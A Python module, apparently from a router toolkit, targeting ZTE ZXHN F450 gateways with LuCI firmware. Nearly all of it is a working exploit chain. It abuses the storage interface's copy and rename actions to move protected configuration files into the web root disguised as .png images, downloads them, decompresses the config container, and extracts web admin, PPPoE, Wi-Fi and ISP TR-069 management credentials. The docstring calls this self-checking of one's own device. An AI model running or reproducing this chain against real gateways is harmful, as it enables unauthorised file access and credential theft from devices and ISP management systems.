# -*- coding: utf-8 -*-
"""中兴 LuCI 分支（天翼网关）：存储接口越权外带 → 配置解包 → 凭据提取。

适用：ZXHN F450（V2.0.0P1T1）等以 /cgi-bin/luci/* 为管理面的定制固件。
不适用：.gch 框架（见 zte_web.py）、webFac 工厂模式（见 zte_factory.py）。

本模块仅用于自有设备的凭据自查（找回遗忘的管理密码、迁移宽带配置、安全自查）。
不修改设备任何配置、不删除设备任何原有文件；外带副本在 finally 中清理，
并在结束时用 GET 复核 404。
"""
import hashlib
import json
import re
import time
import zlib

from .core import Http, log

CFG_CANDIDATES = (
    "/userconfig/cfg/db_user_cfg.xml",
    "/userconfig/cfg/db_backup_cfg.xml",
)
DOCROOT_MARKERS = ("ct_logo.png", "logo.png", "favicon.ico")
STATIC_SUFFIX = ".png"
STORAGE = "/cgi-bin/luci/admin/storage"

MAGIC = b"\x01\x02\x03\x04"
_TOKEN_RE = re.compile(r"token\s*[:=]\s*['\"]([0-9A-Za-z]{6,})['\"]")
_NAME_RE = re.compile(r'name="([^"]+)"')


class ZteLuciError(Exception):
    """docroot 定位或外带链路失败。"""


def _listing_names(body):
    """openFolder 的返回可能是 JSON 也可能是 HTML 表格，两种都尽量解析出条目名。"""
    if not body:
        return []
    names = []
    try:
        obj = json.loads(body)
    except Exception:
        obj = None
    if obj is not None:
        rows = obj.get("data") if isinstance(obj, dict) else obj
        if isinstance(rows, list):
            for r in rows:
                if isinstance(r, dict):
                    n = r.get("name") or r.get("filename")
                    if n:
                        names.append(str(n))
                elif isinstance(r, str):
                    names.append(r)
        return names
    return _NAME_RE.findall(body)


class ZteLuci:
    def __init__(self, host, port=8080, luci_port=80, timeout=8):
        self.host = host
        self.port = port
        self.luci_port = luci_port
        self.timeout = timeout
        self.static = Http("http://%s:%d" % (host, port), timeout)
        self.luci = Http("http://%s:%d" % (host, luci_port), timeout)
        self._token = None
        self._docroot = None

    # ───────────────────────── 会话 ─────────────────────────
    def login(self, user, password):
        """LuCI 登录：带尾斜杠与不带各试一次，成功判据是能读到 storage 页面。"""
        for path in ("/cgi-bin/luci/", "/cgi-bin/luci"):
            try:
                self.luci.post_form(path, {"username": user, "password": password})
            except Exception as e:
                log("WARN", "登录 %s 异常：%s" % (path, e))
                continue
            probe, pst = self.luci.get(STORAGE + "/settings")
            if pst == 200 and "storage" in (probe or "").lower():
                log("AUTH", "LuCI 会话建立（%s）" % path)
                return True
        return False

    def token(self, force=False):
        """storage 接口的 token 必须实时取；过期值设备一律返回 403。"""
        if self._token and not force:
            return self._token
        for path in (STORAGE + "/settings", STORAGE + "/overview", "/cgi-bin/luci/admin"):
            try:
                body, st = self.luci.get(path)
            except Exception:
                continue
            if st != 200:
                continue
            m = _TOKEN_RE.search(body or "")
            if m:
                self._token = m.group(1)
                return self._token
        log("WARN", "未能在页面中找到 storage token")
        return None

    def _post(self, action, data):
        t = self.token()
        if not t:
            return None, 0
        data = dict(data, token=t)
        try:
            body, st = self.luci.post_form(STORAGE + "/" + action, data)
        except Exception as e:
            log("WARN", "%s 异常：%s" % (action, e))
            return None, 0
        if st == 403:
            t = self.token(force=True)
            if not t:
                return body, st
            data["token"] = t
            try:
                body, st = self.luci.post_form(STORAGE + "/" + action, data)
            except Exception as e:
                log("WARN", "%s 重试异常：%s" % (action, e))
                return None, 0
        if st != 200:
            log("WARN", "%s → HTTP %d" % (action, st))
        return body, st

    # ──────────────────── 存储接口（最小原语）────────────────────
    def open_folder(self, path):
        body, st = self._post("openFolder", {"path": path})
        if st != 200:
            return []
        return _listing_names(body)

    def copy_move(self, src, dst_dir, name=None):
        """opstr=copy|源|目标目录|文件名, fileLists=文件名/"""
        name = name or src.rsplit("/", 1)[-1]
        opstr = "copy|%s|%s|%s" % (src, dst_dir, name)
        body, st = self._post("copyMove", {"opstr": opstr, "fileLists": name + "/"})
        return st == 200

    def rename(self, old, new):
        body, st = self._post("rename", {"oldName": old, "newName": new})
        return st == 200

    def delete_files(self, path, name):
        body, st = self._post("deleteFiles", {"path": path, "fileLists": name + "/"})
        return st == 200

    # ──────────────────── docroot 定位与外带 ────────────────────
    def find_docroot(self, roots=("/home",), depth=2):
        """从 /home 起 BFS，用静态资源特征文件命中真实 docroot。

        命中的目录必须能列出 DOCROOT_MARKERS 之一，且其 img 子目录可作为落地目录。
        """
        if self._docroot:
            return self._docroot
        seen, queue = set(), [(r, 0) for r in roots]
        while queue:
            path, d = queue.pop(0)
            if path in seen:
                continue
            seen.add(path)
            names = self.open_folder(path)
            if not names:
                continue
            low = [n.lower() for n in names]
            if any(m in low for m in DOCROOT_MARKERS):
                self._docroot = path
                log("DATA", "docroot 命中：%s（%d 条目）" % (path, len(names)))
                return path
            if d >= depth:
                continue
            for n in names:
                if not n or n in (".", ".."):
                    continue
                queue.append((path.rstrip("/") + "/" + n, d + 1))
        return None

    def _static_path(self, docroot, sub, name):
        rel = docroot.rstrip("/")
        path = ("%s/%s/%s" % (rel, sub, name)) if sub else ("%s/%s" % (rel, name))
        return path

    def exfiltrate(self, src, keep=False, suffix=STATIC_SUFFIX):
        """单文件外带：copy → rename 改白名单后缀 → GET → 清理。失败返回 None。"""
        doc = self.find_docroot()
        if not doc:
            raise ZteLuciError("docroot 定位失败（BFS 未命中 %s）" % (DOCROOT_MARKERS,))
        name = src.rsplit("/", 1)[-1]
        sub = "img"
        if not self.open_folder(doc + "/img"):
            sub = ""
        dst_dir = doc + ("/" + sub if sub else "")
        if not self.open_folder(dst_dir):
            raise ZteLuciError("目标目录不可列：%s" % dst_dir)

        tmp = "%s_%d%s" % (re.sub(r"[^0-9A-Za-z]+", "_", name), int(time.time()), suffix)
        if not self.copy_move(src, dst_dir, name):
            log("WARN", "copyMove 返回非 200，仍继续验证 GET（设备可能静默丢弃）")
        if not self.rename(dst_dir + "/" + name, dst_dir + "/" + tmp):
            log("WARN", "rename 失败，按原名外带（可能被后缀白名单拦）")
            tmp = name
        url = "/" + "/".join(x for x in (sub, tmp) if x)
        raw = None
        try:
            data, st = self.static.get(url, raw=True)
            if st == 200 and data:
                raw = data
                log("DATA", "外带成功 %s → %d 字节（sha256 %s）"
                    % (src, len(data), hashlib.sha256(data).hexdigest()[:16]))
            else:
                log("WARN", "GET %s → HTTP %d，字节 %d" % (url, st, len(data or b"")))
        finally:
            if keep:
                log("WARN", "按 --keep-copy 保留副本：%s/%s，请手工清理" % (dst_dir, tmp))
            else:
                self.delete_files(dst_dir, tmp)
                if tmp != name:
                    self.delete_files(dst_dir, name)
                _, cst = self.static.get(url, raw=True)
                if cst == 404:
                    log("INFO", "清理复核：%s → 404，已复原" % url)
                else:
                    log("WARN", "清理复核未通过：%s → HTTP %d" % (url, cst))
        return raw

    # ──────────────────────── 配置解包 ────────────────────────
    @staticmethod
    def decode_cfg(raw):
        """72 字节头 + 分块 zlib。0x04 处为明文总长，0x48 起为 zlib 流。

        先验魔数再解压；魔数或 zlib 头不对直接报错，不要回退去试 AES 密钥池。
        """
        if len(raw) < 0x4A or raw[0:4] != MAGIC:
            raise ValueError("未知容器格式：魔数不是 01 02 03 04")
        total = int.from_bytes(raw[4:8], "big")
        if raw[0x48:0x4A] != b"\x78\xda":
            raise ValueError("0x48 处不是 zlib 流（%s），不要用 AES 密钥池硬试"
                             % raw[0x48:0x4A].hex())
        out, off, seg = bytearray(), 0x48, 0
        while off < len(raw):
            d = zlib.decompressobj()
            try:
                out += d.decompress(raw[off:])
            except zlib.error as e:
                raise ValueError("第 %d 段解压失败（off=0x%x）：%s" % (seg + 1, off, e))
            seg += 1
            if not d.unused_data:
                break
            off = len(raw) - len(d.unused_data)
        text = bytes(out).decode("utf-8", "replace")
        if total and abs(len(text) - total) > max(64, total // 100):
            log("WARN", "明文 %d 字符与头部记录 %d 偏差偏大，可能漏段" % (len(text), total))
        log("DATA", "解包完成：%d 段 → %d 字符（头部记录 %d）" % (seg, len(text), total))
        return text

    # ──────────────────────── 凭据提取 ────────────────────────
    @staticmethod
    def extract_credentials(xml_text):
        """按 <Tbl> 切表 → <Row> 切行 → <DM name val> 取字段。"""
        tables = {}
        for m in re.finditer(r'<Tbl name="([^"]+)"[^>]*>(.*?)</Tbl>', xml_text, re.S):
            rows = []
            for r in re.finditer(r"<Row[^>]*>(.*?)</Row>", m.group(2), re.S):
                fields = {}
                for d in re.finditer(r'<DM name="([^"]+)" val="([^"]*)"', r.group(1)):
                    fields[d.group(1)] = d.group(2)
                if fields:
                    rows.append(fields)
            tables[m.group(1)] = rows
        return {
            "tables": tables,
            "web": tables.get("DevAuthInfo", []),
            "pppoe": tables.get("WANCPPP", []),
            "wifi": tables.get("WLANPSK", []) + tables.get("WLANCfg", []),
            "tr069": tables.get("MgtServer", []),
        }

    @staticmethod
    def summarize(creds):
        out = []
        for key in ("web", "pppoe", "wifi", "tr069"):
            rows = creds.get(key) or []
            out.append("%-6s 表行数=%d" % (key, len(rows)))
        out.append("tables 共 %d 张" % len(creds.get("tables") or {}))
        return out